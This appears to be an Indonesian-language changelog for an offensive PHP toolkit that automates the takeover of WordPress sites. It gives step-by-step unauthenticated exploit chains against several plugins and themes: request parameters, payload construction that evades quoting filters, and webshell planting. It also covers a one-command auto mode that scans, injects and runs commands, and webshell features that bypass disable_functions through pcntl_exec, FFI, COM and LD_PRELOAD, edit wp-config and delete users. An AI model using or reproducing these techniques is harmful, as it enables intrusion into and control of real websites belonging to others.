  - **Catatan jujur**: di lab WP 7.2 + Elementor 4.4.4 eksekusi `[hfe_current_year]` **belum kebukti** — shortcode di atribut `<input>` dibuang `wp_kses_one_attr` (input bukan tag allowed post) dan breadcrumb (widget dynamic `is_dynamic_content()=true`) dirender live setelah `do_shortcode()` di `Document::print_elements()`; yang kebukti cuma bracket mentah nyangkut di output/cache elemen. Karena itu probe cuma nandain `raw_reflect` sebagai **indikasi**; `executed` baru muncul kalau stack target memang nge-`do_shortcode` output widget di teks. Tidak ada gadget file-write/eval di HFE → bukan jalur shell.

### v3.6.1 — fix false-positive verify shell (soft-404 "Halaman ini tidak ada") + kandidat cwd wp-symposium

- **Gejala**: `wp-symposium` (dan modul lain) dilaporin `ACCESS GRANTED` padahal waktu URL shell dibuka di browser yang muncul halaman **"Halaman ini tidak ada / Alamatnya mungkin salah ketik atau halamannya sudah dipindah. Mulai lagi dari sini:"** (halaman 404/soft-404 host).
- **Akar masalah**: `verify_shell()` lama cuma ngecek body respons mengandung string `BBHX_OK` dari request `GET <shell>?bbhx=echo+BBHX_OK`. Host soft-404 (balas HTTP 200 + halaman error yang mantulin URL asli, mis. di `<link rel="canonical">` / teks URL) jadi ikut memuat `BBHX_OK` → false positive; shell-nya sendiri gak pernah ada.
- **Fix verifikasi** (`lib/core.php`): `verify_shell()` sekarang pakai `verify_shell_probe()` — aksi `?bbhx=php&c=<base64>` yang `echo` **token acak** `BBHX_OK_<hex>` (token cuma ada di body kode base64, **gak pernah muncul di URL**), respons harus HTTP 200 + token. Fallback shell lama (v1–v3, `echo BBHX_OK` mentah) lewat `verify_shell_body_ok()`: body wajib output polos (`BBHX_OK`, tanpa HTML/`<`/`bbhx=`), jadi halaman 404 yang mantulin query ditolak. Dipakai semua modul (lewat `verify_shell()`) + probe paralel `mod-pe` (`pe_probe_seq`, token acak) + `mod-gravityforms` (probe token acak).
- **wp-symposium** (`lib/mod-basic.php`): kandidat URL shell diperluas lewat `wps_candidates()` — `uploader_dir=./<rand>/` relatif ikut cwd PHP, jadi selain folder script & root WP, dicoba juga root host + ancestor base (WP di subdir `/blog` dengan cwd `public_html`), `wp-admin/`, `wp-content/`, `plugins/`, folder plugin, `server/`, `uploads/`, plus field `url` dari response JSON handler; duplikat dibuang. Error dari handler (`files[0].error`) dicatat di `--debug`.
- **Selftest** 52 cek hijau (+2: `verify shell anti false-positive` — token gak ada di URL, body 404 yang mantulin `?bbhx=echo BBHX_OK` ditolak; `wp-symposium kandidat cwd` — WP root & subdir).
- **Tes lab Linux** (WSL, WP 7.2 SQLite, `php -S 127.0.0.1:8092` + router soft-404 HTTP 200 yang mantulin URL, wp-symposium 14.11 asli, `index.php` di-`chdir()` ke induk WP buat simulasi cwd = folder induk): logika lama → `code=200 hasBBHX_OK=YES-FALSE-POSITIVE`; `verify_shell` baru ke URL yang gak ada → `false`; `try_wpsymposium` → `http://127.0.0.1:8092/bbhxff7f6aa4e5/bbhx.php` (di root host, bukan folder script), `verify_shell` OK, `?bbhx=echo BBHX_LIVE` → `BBHX_LIVE`; plugin gak ada di host soft-404 → `NULL` (bukan false positive). Lab dibersihin.
- **Catatan**: kalau URL shell yang bener dibuka di browser tanpa parameter, shell v4 balas body kosong (bukan halaman 404). Kalau muncul halaman "Halaman ini tidak ada…", berarti yang kebuka halaman 404 host — pakai URL yang dikasih baris `shell:`/`pakai:` (`<url>?bbhx=echo+id` atau `panel`).

### v3.6.0 — lane tema: Flozen / Zella (NasaTheme) unauth font ZIP upload → shell

- **Modul baru `lib/mod-nasa-fonts.php`** (prefix `nasa_font_*` + `try_nasa_fonts()`) — dua tema premium NasaTheme yang pakai handler AJAX sama:
  - **Flozen (`flozen-theme`) ≤ 1.5.0** — CVE-2025-49071 (fixed 1.5.1), fungsi `flozen_add_new_custom_font()`.
  - **Zella (`zella-theme`) ≤ 2.6.2** — CVE-2026-75873 (fixed 2.6.3), font upload action tanpa capability/nonce.
  - **Alur** (1 POST multipart tanpa cookie/nonce): `POST /wp-admin/admin-ajax.php` `action=wp_handle_upload` + file `zip_packet_font=@<8hex>.zip` (`Content-Type: application/zip`). Handler tema nge-unzip ke `wp-content/uploads/nasa-custom-fonts/<nama arsip sebelum titik pertama>/` tanpa filter ekstensi. ZIP payload dibikin `zip_store_manual()` (fallback tanpa ext-zip): 1 entry `<shell>` = `shell_code()` (shell v4), lalu kandidat URL `.../nasa-custom-fonts/<dir>/<shell>` diverifikasi `verify_shell()` (`?bbhx=echo BBHX_OK`). Response AJAX biasa aja (gak nunjukin sukses) — sukses cuma kalau verify lolos.
  - **Syarat**: tema **aktif**, single-site (atau multisite yang ngizinin zip), uploads writable. Versi tema ≥ fixed → skip (warning "sudah ditambal"); versi gak diketahui → tetap dicoba (bisa false positive, dilaporin di plan).
- **Recon tema**: `enum_themes()` sekarang probe juga `probe_theme_slugs()` (`flozen-theme`, `zella-theme`) walau gak muncul di HTML — GET `/wp-content/themes/<slug>/style.css`, parse `Theme Name:` + `Version:`, simpan `name` + `active` (kelihatan di homepage) + `source` (`page`/`probe`). Output `THEMES` nandain `(aktif)`.
- **`vuln_db()` nambah `'themes'`** (`flozen-theme` max `1.5.0` CVE-2025-49071, `zella-theme` max `2.6.2` CVE-2026-75873, tipe `Upload -> RCE`); `vuln_hits($plugins, $wpVersion, $themes = [])` cocokin tema (versi null → `unknown_version`); `scan`/`vuln`/`auto`/`gather_recon` ikut ngirim themes + `scan` record `vulns` (termasuk hit tema); `vuln` sekarang juga enum tema.
- **`auto`**: `auto_vector_map()` nambah `flozen-theme`/`zella-theme` (kind `shell`); `auto_plan()` ambil versi dari `$recon['themes'][$slug]`; tema yang versinya udah patched gak masuk plan. `acquire_shell()` tahap **1a** (setelah wp-file-manager, sebelum plugin unauth lain) coba tiap tema NasaTheme rentan yang terdeteksi, hormat `--only`/`--skip` (slug `flozen-theme`/`zella-theme`), skip kalau versi ≥ fixed.
- **Selftest** 50 cek hijau (+3 cek: `vuln tema` — hits 1.3.4/2.0.7, 1.5.1/2.6.3 aman, null → unknown_version, sinkron `vuln_db` ↔ probe; `auto tema` — plan `flozen-theme` 1.3.4 kind shell CVE-2025-49071, zella 2.6.3 gak masuk, `--only`/`--skip`; `nasa-font` — ZIP payload 1 entry shell v4 lint bersih, nama entry/`nasa_font_shell_name`, URL uploads/nasa-custom-fonts/<dir>/<shell>).
- **Tes lab Linux** (WSL, WP 7.2 SQLite, `php -S 127.0.0.1:8090`, **tema mock** — lihat catatan jujur di bawah): `scan` → `THEMES (2)`: `flozen-theme 1.3.4`, `zella-theme 2.0.7` + hit `CVE-2025-49071`/`CVE-2026-75873`; `auto --only flozen-theme --auto-cmd "id"` → `ACCESS GRANTED` shell `wp-content/uploads/nasa-custom-fonts/bbhx53907d28/bbhx.php` [flozen-theme font upload] → `uid=0(root)` exit 0; hanya zella terpasang + `auto --only zella-theme` → shell `[zella-theme font upload (CVE-2026-75873)]` → `id` OK; negatif: style.css zella dinaikin `2.6.3` + handler diminta nonce → `vuln` gak hit, `auto --only zella-theme` → `ACCESS DENIED` exit 1, `shell --only zella-theme` → warning `zella-theme v2.6.3 sudah ditambal (fixed 2.6.3) -> skip` + exit 1.
- **Catatan jujur**: ZIP tema **Flozen/Zella asli gak bisa didapat** (premium ThemeForest; gak di wp.org/GitHub/GPL gratis — semua mirror bayar/Cloudflare). Lab pakai **tema mock** (`flozen-theme 1.3.4`, `zella-theme 2.0.7`) yang ngereplikasi handler AJAX rentan (validasi tipe ZIP, ekstrak ke `uploads/nasa-custom-fonts/<nama sebelum titik>/`); bukan kode vendor asli. **Belum dites**: tema asli Flozen/Zella, multisite (zip diblok default), handler Zella asli yang nama action-nya beda.

### v3.5.0 — tampilan tema "blood & neon" (seram ala hacker)

- **Tema output baru** (`lib/core.php`) — semua action ikut kena:
  - **Banner pembuka**: logo `BBHX` (ANSI Shadow) warna merah darah + tagline hijau toxic (sejak v3.10.0: `W O R D P R E S S  /  P H P 2 S H E L L  T O O L K I T`), versi + `// no trace. just root.`. Startup juga nampilin baris `» LANE <wp|PHP2SHELL>  » TARGET <url>  » ACTION <action>` (sebelum v3.10.0: `» TARGET <url>  » ACTION <action>`).
  - **Banner usage/`--help`**: tengkorak ASCII (mata merah menyala) + logo + tagline.
  - **Warna 256-color**: merah darah `r`/`R`, hijau toxic `g`/`toxic`, cyan neon `c`, belerang `y`, tulang `bone`/`w`, abu `ash`/`br`, merah menyala `eye`, hijau `g`/`g` dll. Mapping lama (`r/g/y/b/m/c/w/br/B`) tetap jalan.
  - **Tag & header**: `[+]` hijau toxic, `[*]` cyan, `[!]` kuning, `[-]` merah, `·` abu; header seksi jadi `▓▒░ TITLE ░▒▓ ──────────` (crimson + garis merah gelap).
  - **Kotak alert dobel** `bbhx_box()`: `>> ACCESS GRANTED` (hijau) waktu shell dapat (di `auto`/`exploit` dan `shell`: target, shell, method, info) dan `>> ACCESS DENIED` (merah) waktu `auto` gagal total (result + tip).
  - **Aman buat script**: `--json` tetap bersih tanpa ANSI/banner (stdout cuma JSON valid); `--no-color` / `NO_COLOR` bikin semua plain text (tanpa escape), banner & kotak tetap kebaca.
- **Selftest** 47 cek hijau (+1 cek `tema output`: banner skull+logo, `col()` 256 on/off, `bbhx_box_text` ACCESS GRANTED/DENIED, `head_text` ▓▒░).
- **Tes lab Linux** (WSL, WP 7.2 SQLite, locateandfilter 1.7.1): `auto --auto-cmd "id -un"` → banner + `▓▒░` header + kotak `>> ACCESS GRANTED` (target/shell/method/info) + cmd `root` + `AUTO SELESAI`; `--json` → JSON valid `tool.version 3.5.0`, tanpa ANSI; `--skip locateandfilter` → kotak `>> ACCESS DENIED` + `auto gagal`, exit 1; `--help --no-color` → tengkorak + logo + bantuan plain.

### v3.4.0 — mode FULL AUTO: scan → plan → inject → info → cmd dalam satu perintah

- **Action baru `auto`** (`lib/auto.php`, alias `exploit` sekarang = `auto`; `php bbhx.php -u <url> auto`) — satu perintah jalanin seluruh rantai tanpa milih modul manual:
  1. **scan** — `cmd_scan()` (recon lengkap: WP, plugin + versi, theme, user, uploads, checks, hit `vuln_db()`).
  2. **plan** — `auto_plan()` nyusun vektor dari `vuln_hits()` + plugin terdeteksi: `slug`, versi, CVE, jenis (`shell` / `admin` / `reset` / `info`), metode, status aktif/skip + catatan (mis. versi tidak diketahui). Tampil sebagai daftar `AUTO PLAN (N vektor)`.
  3. **inject** — `acquire_shell()` (semua modul unauth → core `wp2shell` → admin baru/reset `acf-extended`/`the-events-calendar` → login + upload/editor) **plus** auto-inject non-shell `ics-calendar` (args injection via `data-args`, pakai fungsi yang sama dengan action `ics`; `--page`/`--args-key`/`--view`/`--ics-url` berlaku) kalau plugin terdeteksi. `acquire_shell()` sekarang menghormati `--only`/`--skip` (slug plugin, alias `core` ↔ `wp2shell`, `elfinder` ↔ `wp-file-manager`).
  4. **info** — `shell_quick_info()` (PHP/user/WP/SAPI/shell v + engine).
  5. **cmd** — otomatis jalanin `whoami` (atau `--auto-cmd "CMD"`) lewat shell; output ditampilin + masuk record `auto_cmd`.
  6. **laporan** — `AUTO SELESAI (X dtk)` berisi ringkasan tiap tahap (`ok` / `fail` / `skip`), URL shell + panel + hint upgrade, plus JSON `auto` (`stages`, `secs`, `shell`, `ics_inject`).
- **Opsi baru**: `--only a,b` (cuma vektor slug ini), `--skip a,b` (lewati slug ini), `--dry-run` (scan + plan doang, gak ada request inject), `--auto-cmd CMD` (command pasca-shell; default `whoami`). Kalau `--only` cuma berisi vektor non-shell (mis. `ics-calendar`), tahap inject shell dilewati dan exit 0 asal info-inject OK. Gagal total (gak ada shell & gak ada info-inject) → exit 1 jujur.
- **Selftest** 46 cek hijau (+1 cek `auto plan`: vektor dari `vuln_db` untuk locateandfilter/ics-calendar/wp-file-manager, filter `--only`/`--skip`, `auto_list_opt`, alias `core` ↔ `wp2shell`, `auto_has_shell_vector` info-only vs shell vs kredensial).
- **Tes lab Linux** (WSL Ubuntu 24.04, PHP 8.3.6, WP 7.2 SQLite, `locateandfilter 1.7.1` + `ics-calendar 12.3.2` aktif, page 7 shortcode ICS): `auto --dry-run` → scan + `AUTO PLAN (1 vektor) locateandfilter` lalu berhenti; `auto --auto-cmd "id -un; uname -s; pwd"` → scan → plan → `AUTO INJECT` (locateandfilter) → `SHELL OK` `wp-content/uploads/bbhx.php` → `info : PHP 8.3.6 | root | WP 7.2 | cli-server | shell v4 (shell_exec)` → cmd `root` / `Linux` / `.../uploads` → `AUTO SELESAI (1.2 dtk)`; `--json` → JSON valid (`tool.version 3.4.0`, `auto.stages` 4 tahap, `auto_plan`, `shell`, `auto_cmd`); `--only ics-calendar --page "/?page_id=7"` → skip shell, `ics_inject ok` title `BBHX-ICS-…`, exit 0; full auto dengan ICS → shell + `ics_inject ok` + info + `whoami` → `root`; negatif: `--skip locateandfilter` → `inject skip`, `auto gagal`, exit 1; `--only ics-calendar` tanpa halaman kalender → `ics_inject fail data-args key tidak ketemu`, exit 1. **Belum dites**: auto di target dengan plugin butuh payload server (activitypub/wp-rocket), `--only wp2shell` live, auto via kredensial login-only, `--auto-cmd` multi-baris.

### v3.3.0 — modul ICS Calendar (≤ 12.3.2): unauth AJAX args injection, feed/SSRF & opsi

- **Asal temuan**: patch-diff rilis keamanan **ICS Calendar 12.3.2 → 12.4.0** (wp.org, 2026-12-31, changelog "Security improvements: Refactored `r34ics_ajax()` with additional data security and validation logic…"); **belum ada CVE publik**.
- **Modul baru `ics-calendar`** (`lib/mod-icscalendar.php`, prefix `ics_`; **bukan jalur shell** — action CLI `ics`):
  - **Root cause (12.3.2)**: handler `wp_ajax_nopriv_r34ics_ajax` (`r34ics-ajax.php`, tanpa nonce) loop sanitasi `if (!in_array($key, array_keys($valid_atts))) { continue; }` → key asing (mis. `js_args[args][...]`) **tetap** di `$args`; `display_calendar()` lalu `array_merge($this->shortcode_defaults, $args); extract($args);` → variabel lokal `$args` tertimpa array mentah attacker. Di 12.4.0: key invalid di-`unset`, `ctype_xdigit($_POST['args'])`, limit panjang (url 4096 / lain 256 / array 64 node; filter `r34ics_ajax_input_length_limit`, `r34ics_ajax_long_input_length_limit`, `r34ics_ajax_array_node_limit`), cek `is_scalar` + required params, `extract` dipindah setelah validasi.
  - **Yang bisa dilakukan unauth**: `POST /wp-admin/admin-ajax.php` `action=r34ics_ajax&args=<key>&subaction=display_calendar` + `js_args[args][view]=month&js_args[args][title]=<marker>` → render kalender dengan args bebas (title attacker tampil di `<div class="ics-calendar-title">`); tambah `js_args[args][url]=<feed ICS>` → target fetch feed external/render event attacker (tetap lewat `wp_http_validate_url`, jadi SSRF publik/URL yang di-allow `r34ics_allowed_hosts`); `print=true&ajax_key=<key>` → template `calendar-*.php` manggil `_ajax_container_attributes($args)` → `_ajax_args_update()` → **`update_option('r34ics_ajax_args_<hex>', $args)`** nimpa opsi milik key halaman (plus `r34ics_feed_urls` nyimpen URL attacker, `r34ics_ajax_args_<hex>` bebas hex = DB bloat). Efek lanjutan: `js_args[args][limitdays]` string → fatal `Unsupported operand types: string + int` di `display_calendar_date_range()` (kalender rusak sampai halaman di-load ulang / sampai opsi dirender ulang).
  - **Deteksi**: `ics_version()` baca `Stable tag` di `/wp-content/plugins/ics-calendar/readme.txt` (fallback header `Version:` di `ics-calendar.php`); `ics_ver_vuln()` `< 12.4.0`. `probe_plugin_slugs()`, `probe_plugin_statics()`, `probe_plugin_files()`, dan `vuln_db()` (`max 12.3.2`, CVE `belum ada (fixed 12.4.0)`, tipe `Args injection/SSRF`) ditambah `ics-calendar`.
  - **CLI `ics`** (`cmd_ics()`): `--page PATH` (default `/`) → `ics_extract_keys()` ambil `data-args="<hex>"` dari container `r34ics-ajax-container` (fallback hex 32 char); atau `--args-key HEX`; `--title T` (default `BBHX-ICS-<6hex>`), `--view V` (default `month`), `--ics-url URL`, `--overwrite`. Verifikasi: marker muncul di body + `ics-calendar-title`. Negatif: versi ≥ 12.4.0 → skip; key gak dikenal → response kosong → exit 1 jujur.
- **Selftest** 45 cek hijau (+1 cek `ics-calendar builder`: `ics_ver_vuln` 12.3.2/12.4.0/12.4.1/null, `ics_extract_keys` container + tolak hex non-hex, `ics_valid_key`, `ics_ajax_fields`, `ics_marker`).
- **Tes lab Linux** (WSL Ubuntu 24.04, PHP 8.3.6 `cli-server`, WP 7.2 SQLite, `ics-calendar 12.3.2` asli wp.org aktif, page ID 6 `[ics_calendar url="http://127.0.0.1:8091/feed.ics" view="month"]`, feed server 8091): `ics --page "/?page_id=6" --title BBHX_ICS_LIVE_OK` → `ics-calendar 12.3.2 -> rentan`, 1 key `4829ba1a…`, `args injection OK` + judul marker di response; `--ics-url http://127.0.0.1:8091/feed.ics --overwrite` → marker + `opsi r34ics_ajax_args_4829… ditimpa (print button muncul)`; cek opsi via wp-cli = `{"title":"BBHX_ICS_OVW","view":"month",...,"print":"true","ajax_key":"4829…"}`; GET page 6 me-render ulang shortcode → opsi balik ke default (overwrite non-persisten tanpa page cache); `vuln` nampilin hit `ics-calendar 12.3.2 [belum ada (fixed 12.4.0)]`. Negatif: `Stable tag` dipalsuin `12.4.0` → skip exit 1; `--args-key deadbeefdeadbeef` → `code 200 len 0`, gagal jujur exit 1. **Belum dites**: ics-calendar 12.4.0 asli (cuma readme dipalsuin), `r34ics_allowed_hosts` kosong (SSRF ke host publik saja), multisite, page cache yang bikin overwrite persisten.

### v3.2.0 — modul unauth LocateAndFilter (CVE-2026-116625): cache-preview.json di-include → RCE

- **Modul unauth baru `locateandfilter`** (`lib/mod-locateandfilter.php`, fungsi prefix `laf_` + `try_locateandfilter()`) — LocateAndFilter ≤ 1.7.1 (semua versi gratis yang ada; plugin ditutup di wp.org 2026-12-04, belum ada patch):
  - **Alur 2 POST tanpa cookie/nonce** (target Linux): (1) `POST /wp-content/plugins/locateandfilter/admin/partials/locate-and-filter-preview.php` dengan `locate-anything-source=post`, `locate-anything-googleplaces=1`, `locate-anything-marker-type=awesome`, `locate-anything-usergeolocation-zoom=1`, `locate-anything-marker-color=red`, `locate-anything-marker-symbol-color=white`, `locate-anything-marker-symbol=<PHP payload>` → nonce check di file itu dikomentari, `generateJSON($_POST,false)` nulis marker mentah lewat `wp_json_encode` ke `wp-content/uploads/locateandfilter-cache/cache-preview.json` (`map_id` dipaksa `preview`); (2) `POST /wp-admin/admin-ajax.php?action=getMarkers` (`map_id=preview`, `0=base64(path relatif)`, `1=base64(isi shell)`) → `getMarkers()` (hook `wp_ajax_nopriv_getMarkers`, nonce check juga dikomentari) → `Locate_And_Filter_Tools::get_local_file_contents()` nge-**include** cache `.json` → payload jalan, nulis shell ke `ABSPATH.<path>` (default `wp-content/uploads/<shell>`), lalu `exit`.
  - **Payload anti-magic-quotes**: `laf_payload()` ditulis tanpa kutip tunggal/ganda/backslash (jalur preview kena `wp_magic_quotes` + `urldecode` + `wp_json_encode`), `while(ob_get_level())ob_end_clean();` buang JSON di sekitarnya, `file_put_contents(ABSPATH.base64_decode($_POST[0]), base64_decode($_POST[1]))` nulis shell base64, cetak penanda `[TEE6T0s=]` (`[LA:OK]`) hanya kalau tulis sukses (gagal → `[RkFJTA==]`), lalu `exit`.
  - **Deteksi**: `probe_plugin_slugs()` + `probe_plugin_statics()` (`readme.txt`, `README.txt`) + `probe_plugin_files()` (`locateandfilter.php`); `enum_plugins()` punya kasus khusus `locateandfilter`: readme asli di zip bernama **`README.txt`** (huruf besar → 404 di Linux), versi dibaca dari `Stable tag` di situ (1.7).
  - `vuln_db()` nambah `locateandfilter` max `1.7.1` (CVE-2026-116625, `Cache include -> RCE`); `acquire_shell()` coba modul ini di antrean unauth; versi > 1.7.1 → skip (dianggap patched).
  - **Linux-only**: `preview.php` motong path pakai `explode('/wp-content/', dirname(__FILE__))`; di PHP Windows `dirname` pakai backslash → include `wp-load.php` gagal → langkah 1 gak nulis cache → modul balas `null` dengan warning jujur (gak ngaku sukses). `laf_uploads_rel()` nurunin path uploads relatif dari URL (default `wp-content/uploads/`, dukung subdir `/blog` + uploads kustom).
- **Selftest** 44 cek hijau: tambah cek `locateandfilter` (payload tanpa kutip/backslash + lint bersih + simulasi include cache JSON → nulis file + penanda `[LA:OK]`), `laf_uploads_rel`, dan sinkronisasi `vuln_db` ↔ probe (14 plugin).
- **Tes lab Linux** (WSL Ubuntu 24.04, PHP 8.3.6 `cli-server`, WordPress 7.2 + SQLite, plugin asli `locateandfilter.1.7.1` dari zip wp.org, aktif): `vuln` ngasih hit `locateandfilter 1.7 [CVE-2026-116625]`; `shell` **tanpa `-U/-P`** → `SHELL OK` `http://127.0.0.1:8090/wp-content/uploads/bbhx.php` tipe `locateandfilter (CVE-2026-116625 cache-preview.json include)`; `info` → `PHP 8.3.6 | root | WP 7.2 | cli-server | shell v4 (shell_exec)`; `cmd "id -un; uname -s; pwd"` → `root` / `Linux` / `.../uploads`; `info` via state OK. Negatif: readme dipalsuin `Stable tag: 1.7.2` → modul skip (knownPatched) + `shell belum dapat` jujur; lab Windows Apache 8081 (plugin sama, aktif) → langkah 1 gagal karena backslash → warning "jalur locateandfilter gagal" (jujur), lanjut ke jalur lain. **Belum dites**: target Linux dengan `uploads` di luar `wp-content/uploads` via konstan `UPLOADS` (path diambil dari URL uploads recon; kalau di-alias/CDN bisa meleset), `open_basedir` yang blokir include cache, cache file sudah ada tapi read-only, multisite, PHP 7.2 asli (payload cuma pakai sintaks PHP 5-compatible).

### v3.1.0 — shell v4: bypass pcntl/LD_PRELOAD, aksi WP lanjutan (theme/plugin/post/user/wp-config), panel tab WordPress + CLI wp-actions

- **Payload webshell naik ke bbhx shell v4** (`lib/shell.php:shell_code($key = null)`, ~74 KB, PHP 7.2+, tetap kompatibel `?bbhx=<command>`):
  - **Bypass `disable_functions` diperluas** — urutan engine sekarang: `shell_exec → exec → system → passthru → popen → proc_open → pcntl_exec → FFI → COM → LD_PRELOAD`.
    - **pcntl_exec**: kalau `pcntl_fork`/`pcntl_exec`/`pcntl_waitpid` ada & gak di-disable (CLI/FPM Linux) → fork, child `pcntl_exec('/bin/sh', ['-c', cmd > out 2>&1])`, parent `pcntl_waitpid` lalu baca file temp `.bbhx-<hex>.out` (gagal → exit 127 / `SIGKILL`).
    - **LD_PRELOAD** (engine terakhir, Linux x86_64 glibc): `.so` kecil (~14 KB) di-embed gzip+base64 di payload (`lib/shell-ldpreload.b64`, sumber `lib/shell-ldpreload.c`, placeholder `__BBHX_LDP__` diganti waktu `shell_code()`). Payload tulis `.bbhx-<hex>.so` ke temp, set env `LD_PRELOAD`/`BBHX_CMD`/`BBHX_OUT`, trigger `mail()` (fallback `error_log(..., 1, ...)`) → child `sendmail_path` memuat `.so` → constructor `fork()` + child `execl /bin/sh -c "$BBHX_CMD"` dengan stdout/stderr ke `BBHX_OUT` → payload baca output → restore env + hapus `.so`. Syarat: Linux glibc, `mail()`/`error_log()` + `putenv()` tidak di-disable, zlib ada, `sendmail_path` nunjuk binary yang ada. Kalau file output gak kebentuk → dianggap gagal (jujur, lanjut pesan "semua exec function disabled").
    - `info` nambah `shell_version: 4`, `bypass: {pcntl_exec, ffi, com, ld_preload}`, `ext.pcntl`, `ext.ld_preload` (di samping `ext.ffi`/`ext.com`/`ext.proc_open` dkk).
  - **Aksi WP lanjutan** (semua via `bbhx_s_wp_load()`; tanpa WordPress → error JSON jujur `wp-load.php tidak ketemu / gagal load WordPress`):
    - `wpthemes` → `{ok, current, count, items:[{slug, name, version, active}]}`.
    - `wpplugin&op=activate|deactivate|delete&file=<plugin>` / `op=upload&zip=<base64>`: activate (`activate_plugin()`, WP_Error `unexpected_output` tapi plugin aktif → tetap ok + `warning`); deactivate; delete = deactivate dulu lalu hapus file/folder di `WP_PLUGIN_DIR` (validasi realpath di dalam plugin dir); upload = decode zip → extract (`ZipArchive`, skip `..`/absolute) fallback `WP_Filesystem()` + `unzip_file()` → `{ok, op, dir, files, note}`.
    - `wpposts[&type=post|page|attachment|any][&status=any|...][&n=50][&q=]` → `{ok, count, items:[{id, title, type, status, date, author, url}]}` (maks 200).
    - `wppost&op=create|update|delete[&id=][&title=][&content=][&status=publish][&type=post][&force=1]` → `wp_insert_post`/`wp_update_post`/`wp_delete_post` (default force; `force=0` → trash).
    - `wpusers` → `{ok, count, items:[{id, login, email, roles, registered}]}` (maks 200).
    - `wpuserdel&login=|&id=[&reassign=]` → `wp_delete_user($uid, $reassign ?: null)`; login/ID harus ada; reassign harus user valid.
    - `wpconfig` (GET) → `{ok, path, writable, bytes, backup, table_prefix, defines:{...string defines...}}`; `wpconfig&set=KEY&val=VAL` → replace `define('KEY', ...)` yang ada atau sisipkan sebelum komentar `stop editing` / sebelum `require ... wp-settings.php` / akhir file (nilai di-escape kutip+backslash), backup sekali ke `wp-config.php.bbhx-bak`, `opcache_invalidate` → `{ok, path, key, action:replaced|added, backup}`; `wpconfig&restore=1` → copy balik `.bbhx-bak` lalu hapus backup → `{ok, path, restored_from}`.
  - **Panel**: tab baru **WordPress** (Users / Plugins / Themes / Posts / wp-config; aksi `wpusers`/`wpuserdel`/`wpplugins`/`wpplugin`/`wpthemes`/`wpposts`/`wppost`/`wpconfig` semua lewat `U(q)` → ikut `k`). Header info nampilin `sh v4 <engine>`; `var K='<key>'` dan `<title>bbhx panel</title>` tetap.
- **CLI baru** (`bbhx.php`, `lib/commands.php`):
  - `wpthemes`, `wpposts [--type T] [--status S] [--limit N] [--search Q]`, `wppost --op create|update|delete [--id N] [--title T] [--content C|--local FILE] [--status S] [--type T]`, `wpplugin --op activate|deactivate|delete|upload [--plugin FILE] [--local ZIP]`, `wpusers`, `wpuserdel --wp-user LOGIN | --id N [--reassign ID]`, `wpconfig [--set NAMA=NILAI] [--restore]`.
  - `upgrade` target sekarang **shell v4** (dari v1/v2/v3; `--force` tulis ulang v4 + kunci baru); pesan "sudah v4". Semua pesan shell v3 → v4; state `sv = 4`.
  - Opsi baru: `--op`, `--plugin`, `--type`, `--status`, `--limit`, `--search`, `--title`, `--content`, `--id`, `--reassign`, `--set`, `--restore` (`--local` dipakai ulang buat upload zip plugin / konten post dari file).
- **Selftest** 42 cek hijau: cek `shell_code` v4 (kunci, placeholder `__BBHX_KEY__`/`__BBHX_LDP__` hilang, blob `.so` tertanam, `pcntl_exec`/`bbhx_s_exec_ldpreload`, aksi WP + fungsi wpconfig/wpplugin/wppost, tab WordPress + `U('wpusers')`/`U('wpconfig')`), `shell_stamp` sv=4, runtime `info` (`shell_version=4`, `bypass`), runtime `wpconfig` di `wp-config.php` palsu (get defines, set tambah + escape kutip `a'b`, set replace `DB_NAME`, backup, restore byte-identik, backup terhapus), aksi WP tanpa WordPress → error jujur.
- **Tes lab** (WordPress 7.0.1 + MariaDB, Apache 8081; state lama shell v3): `upgrade` in-place v3 → v4 OK (`shell v4 aktif (exec_engine=shell_exec)`), state `sv=4` + kunci baru; `info` nampilin `shell: v4 | exec_engine=shell_exec | panel_key=ya | bypass=-` (Windows: `ld_preload/pcntl` false); `panel` HTML memuat tab WordPress (`data-t="wp"`, `U('wpusers')`, `U('wpposts')`, `U('wpplugin')`, `U('wpconfig')`); `upgrade` lagi → "sudah v4"; `wpthemes` (twentytwentyfive aktif, 3 theme); `wpusers` (4 user); `wpposts --type any` (3 item); `wppost create` → #29 draft → `wpposts --search "BBHX Test"` ketemu → `update` publish → `delete` force; `wpconfig` get (15 define) → `--set BBHX_TEST_FLAG=abc123` (added, backup) → `--set ...=def456` (replaced, tetap 1 define) → `--restore` (file asli balik, `.bbhx-bak` hilang); `wpplugin activate/deactivate hello.php` OK; `wpplugin upload` zip dummy `bbhxdummy` → `activate` → `delete` (folder hilang, `wpplugins` balik 2); `wpadmin bbhx_delme` → `wpuserdel --wp-user bbhx_delme --reassign 1` OK → user hilang. **Belum dites**: pcntl_exec & LD_PRELOAD end-to-end via PHP di Linux (di mesin tes gak ada pcntl/ffi/com; `.so` LD_PRELOAD sudah dites terpisah di WSL: `LD_PRELOAD=... /bin/true` dengan `BBHX_CMD` → output benar, roundtrip base64→gunzip byte-identik; trigger `mail()` PHP belum), `wpplugin` zip dengan struktur aneh (symlink/zip bomb), multisite, `wpconfig` di file read-only.

### v3.0.0 — webshell v3: panel ber-kunci, bypass disable_functions (FFI/COM), aksi WP (wpadmin/wpplugins/wpcli/dump) + upgrade shell lama

- **Payload webshell naik ke bbhx shell v3** (`lib/shell.php:shell_code($key = null)`, single-file ~45 KB, PHP 7.2+, tetap kompatibel `?bbhx=<command>`):
  - **Kunci panel** (`BBHX_KEY`): `panel` sekarang wajib `&k=<key>` (`hash_equals`; kosong/salah → `403 Forbidden`). Kunci random `k<16hex>` di-generate per proses (`shell_key()`), ditanam di payload saat install/upgrade (plugin zip, editor snippet, polyglot, `upgrade`), dan disimpan di state `shell.key` + `shell.sv = 3` (`shell_stamp()`). `?bbhx=<cmd>` mentah dan aksi lain tetap **tanpa kunci** (kompatibel; level keamanannya sama dengan raw command). Kunci cuma penghalang panel di browser — bukan autentikasi kuat (kunci ada di isi file payload).
  - **Bypass `disable_functions`**: exec engine nambah fallback **FFI** (`_popen` msvcrt / `popen` libc via `FFI::cdef`, kalau ekstensi FFI aktif dan `ffi.enable` bukan false/0/off) lalu **COM** (`WScript.Shell`, `com_dotnet`, Windows). `info` nambah `shell_version: 3`, `key_required`, `exec_engine` (engine pertama yang kepakai), `ext.ffi`, `ext.com`, `ext.wp_cli_phar`. Urutan: `shell_exec → exec → system → passthru → popen → proc_open → ffi → com`; kalau semua mati → pesan jujur `[bbhx] semua exec function disabled (...)`.
  - **Aksi WP baru** (butuh `wp-load.php`; kalau WordPress gagal di-load → error JSON jujur):
